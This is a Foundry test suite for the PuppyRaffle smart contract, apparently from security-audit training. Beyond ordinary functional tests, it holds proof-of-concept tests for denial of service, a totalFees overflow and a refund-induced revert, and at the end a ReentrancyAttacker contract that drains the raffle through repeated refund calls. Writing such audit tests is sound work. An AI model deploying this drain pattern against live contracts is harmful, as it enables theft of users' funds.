// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test,console} from "forge-std/Test.sol";
import {console2} from "forge-std/console2.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract PuppyRaffleTest is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address playerOne = address(1);
    address playerTwo = address(2);
    address playerThree = address(3);
    address playerFour = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    //////////////////////
    /// EnterRaffle    ///
    /////////////////////

    function testCanEnterRaffle() public {
        address[] memory players = new address[](1);
        players[0] = playerOne;
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        assertEq(puppyRaffle.players(0), playerOne);
    }

    function testCantEnterWithoutPaying() public {
        address[] memory players = new address[](1);
        players[0] = playerOne;
        vm.expectRevert("PuppyRaffle: Must send enough to enter raffle");
        puppyRaffle.enterRaffle(players);
    }

    function testCanEnterRaffleMany() public {
        address[] memory players = new address[](2);
        players[0] = playerOne;
        players[1] = playerTwo;
        puppyRaffle.enterRaffle{value: entranceFee * 2}(players);
        assertEq(puppyRaffle.players(0), playerOne);
        assertEq(puppyRaffle.players(1), playerTwo);
    }

    function testCantEnterWithoutPayingMultiple() public {
        address[] memory players = new address[](2);
        players[0] = playerOne;
        players[1] = playerTwo;
        vm.expectRevert("PuppyRaffle: Must send enough to enter raffle");
        puppyRaffle.enterRaffle{value: entranceFee}(players);
    }

    function testCantEnterWithDuplicatePlayers() public {
        address[] memory players = new address[](2);
        players[0] = playerOne;
        players[1] = playerOne;
        vm.expectRevert("PuppyRaffle: Duplicate player");
        puppyRaffle.enterRaffle{value: entranceFee * 2}(players);
    }

    function testCantEnterWithDuplicatePlayersMany() public {
        address[] memory players = new address[](3);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerOne;
        vm.expectRevert("PuppyRaffle: Duplicate player");
        puppyRaffle.enterRaffle{value: entranceFee * 3}(players);
    }

    //////////////////////
    /// Refund         ///
    /////////////////////
    modifier playerEntered() {
        address[] memory players = new address[](1);
        players[0] = playerOne;
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        _;
    }

    function testCanGetRefund() public playerEntered {
        uint256 balanceBefore = address(playerOne).balance;
        uint256 indexOfPlayer = puppyRaffle.getActivePlayerIndex(playerOne);

        vm.prank(playerOne);
        puppyRaffle.refund(indexOfPlayer);

        assertEq(address(playerOne).balance, balanceBefore + entranceFee);
    }

    function testGettingRefundRemovesThemFromArray() public playerEntered {
        uint256 indexOfPlayer = puppyRaffle.getActivePlayerIndex(playerOne);

        vm.prank(playerOne);
        puppyRaffle.refund(indexOfPlayer);

        assertEq(puppyRaffle.players(0), address(0));
    }

    function testOnlyPlayerCanRefundThemself() public playerEntered {
        uint256 indexOfPlayer = puppyRaffle.getActivePlayerIndex(playerOne);
        vm.expectRevert("PuppyRaffle: Only the player can refund");
        vm.prank(playerTwo);
        puppyRaffle.refund(indexOfPlayer);
    }

    //////////////////////
    /// getActivePlayerIndex         ///
    /////////////////////
    function testGetActivePlayerIndexManyPlayers() public {
        address[] memory players = new address[](2);
        players[0] = playerOne;
        players[1] = playerTwo;
        puppyRaffle.enterRaffle{value: entranceFee * 2}(players);

        assertEq(puppyRaffle.getActivePlayerIndex(playerOne), 0);
        assertEq(puppyRaffle.getActivePlayerIndex(playerTwo), 1);
    }

    //////////////////////
    /// selectWinner         ///
    /////////////////////
    modifier playersEntered() {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);
        _;
    }

    function testCantSelectWinnerBeforeRaffleEnds() public playersEntered {
        vm.expectRevert("PuppyRaffle: Raffle not over");
        puppyRaffle.selectWinner();
    }

    function testCantSelectWinnerWithFewerThanFourPlayers() public {
        address[] memory players = new address[](3);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = address(3);
        puppyRaffle.enterRaffle{value: entranceFee * 3}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        vm.expectRevert("PuppyRaffle: Need at least 4 players");
        puppyRaffle.selectWinner();
    }

    function testSelectWinner() public playersEntered {
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        puppyRaffle.selectWinner();
        assertEq(puppyRaffle.previousWinner(), playerFour);
    }

    function testSelectWinnerGetsPaid() public playersEntered {
        uint256 balanceBefore = address(playerFour).balance;

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        uint256 expectedPayout = ((entranceFee * 4) * 80 / 100);

        puppyRaffle.selectWinner();
        assertEq(address(playerFour).balance, balanceBefore + expectedPayout);
    }

    function testSelectWinnerGetsAPuppy() public playersEntered {
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        puppyRaffle.selectWinner();
        assertEq(puppyRaffle.balanceOf(playerFour), 1);
    }

    function testPuppyUriIsRight() public playersEntered {
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        string memory expectedTokenUri =
            "data:application/json;base64,eyJuYW1lIjoiUHVwcHkgUmFmZmxlIiwgImRlc2NyaXB0aW9uIjoiQW4gYWRvcmFibGUgcHVwcHkhIiwgImF0dHJpYnV0ZXMiOiBbeyJ0cmFpdF90eXBlIjogInJhcml0eSIsICJ2YWx1ZSI6IGNvbW1vbn1dLCAiaW1hZ2UiOiJpcGZzOi8vUW1Tc1lSeDNMcERBYjFHWlFtN3paMUF1SFpqZmJQa0Q2SjdzOXI0MXh1MW1mOCJ9";

        puppyRaffle.selectWinner();
        assertEq(puppyRaffle.tokenURI(0), expectedTokenUri);
    }

    //////////////////////
    /// withdrawFees         ///
    /////////////////////
    function testCantWithdrawFeesIfPlayersActive() public playersEntered {
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
    }

    function testWithdrawFees() public playersEntered {
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        uint256 expectedPrizeAmount = ((entranceFee * 4) * 20) / 100;

        puppyRaffle.selectWinner();
        puppyRaffle.withdrawFees();
        assertEq(address(feeAddress).balance, expectedPrizeAmount);
    }

    function testDenialOfService() public {
        vm.txGasPrice(1);
        uint256 playersLength=100;

        address[] memory players = new address[](playersLength);
        for (uint256 i=0; i<playersLength; i++) {
            players[i] = address(i);
        }
        uint256 gasStart=gasleft();
        puppyRaffle.enterRaffle{value: entranceFee*playersLength}(players);
        uint256 gasUsed = (gasStart - gasleft())*tx.gasprice;
        console2.log("Gas used:", gasUsed);

        address[] memory playersSecond = new address[](playersLength);
        for (uint256 i=0; i<playersLength; i++) {
            playersSecond[i] = address(i+playersLength);
        }
        uint256 gasStartSecond=gasleft();
        puppyRaffle.enterRaffle{value: entranceFee*playersLength}(playersSecond);
        uint256 gasUsedSecond = (gasStartSecond - gasleft())*tx.gasprice;
        console2.log("Gas used second:", gasUsedSecond);
    }

    function testReentrancyRefund() public playersEntered {
    address attacker = makeAddr("Attacker");
    uint256 startingBalanceAttacker = entranceFee*2;
    vm.deal(attacker, startingBalanceAttacker);
    vm.prank(attacker);
    ReentrancyAttacker reentrancyAttacker = new ReentrancyAttacker(puppyRaffle);
    uint256 startingContranctReentrancyAttackerBalance = address(reentrancyAttacker).balance;
    uint256 startingContranctPuppyRaffleBalance = address(puppyRaffle).balance;
    vm.prank(attacker);
    reentrancyAttacker.attack{value: entranceFee}();
    console2.log("Starting Attacker balance:", startingBalanceAttacker);
    console2.log("Starting Contract balance:", startingContranctReentrancyAttackerBalance);
    console2.log("Starting PuppyRaffle balance:", startingContranctPuppyRaffleBalance);
    console2.log("Attacker balance:", address(attacker).balance);
    console2.log("Contract balance:", address(reentrancyAttacker).balance);
    console2.log("PuppyRaffle balance:", address(puppyRaffle).balance);
    }
    function testGetActivePlayerIndexReturnsZeroForMissingAndForIndexZero() public {
        address[] memory players = new address[](1);
        players[0] = playerOne;
        puppyRaffle.enterRaffle{value: entranceFee}(players);

        // First entrant — valid index 0
        assertEq(puppyRaffle.getActivePlayerIndex(playerOne), 0);

        // Never entered — also returns 0
        address stranger = makeAddr("stranger");
        assertEq(puppyRaffle.getActivePlayerIndex(stranger), 0);
    }

    function testTotalFeesOverflow() public playersEntered {
        uint256 slotIndex = 15;
        uint256 packed = uint256(uint160(feeAddress)) | (uint256(type(uint64).max) << 160);
        vm.store(address(puppyRaffle), bytes32(slotIndex), bytes32(packed));

        assertEq(uint256(puppyRaffle.totalFees()), uint256(type(uint64).max));

        uint256 feeThisRound = (4 * entranceFee * 20) / 100;

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        uint64 expectedWrapped = uint64(uint256(type(uint64).max) + feeThisRound);
        assertEq(uint256(puppyRaffle.totalFees()), uint256(expectedWrapped));
        assertLt(uint256(puppyRaffle.totalFees()), 1 ether);
    }
    function testSelectWinnerRevertsAfterRefundInflatesPrizePool() public {
    address[] memory four = new address[](4);
    four[0] = playerOne;
    four[1] = playerTwo;
    four[2] = playerThree;
    four[3] = playerFour;
    puppyRaffle.enterRaffle{value: entranceFee * 4}(four);

    uint256 idx = puppyRaffle.getActivePlayerIndex(playerFour);
    vm.prank(playerFour);
    puppyRaffle.refund(idx);

    assertEq(address(puppyRaffle).balance, entranceFee * 3);

    vm.warp(block.timestamp + duration + 1);
    vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
    puppyRaffle.selectWinner();
}

}

contract ReentrancyAttacker{
    PuppyRaffle puppyRaffle;
    uint256 entranceFee;
    uint256 attackerIndex;
    constructor(PuppyRaffle _puppyRaffle){
        puppyRaffle = _puppyRaffle;
        entranceFee =_puppyRaffle.entranceFee();
    }

    function attack() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackerIndex);
    }
    receive() external payable {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }
    }
}
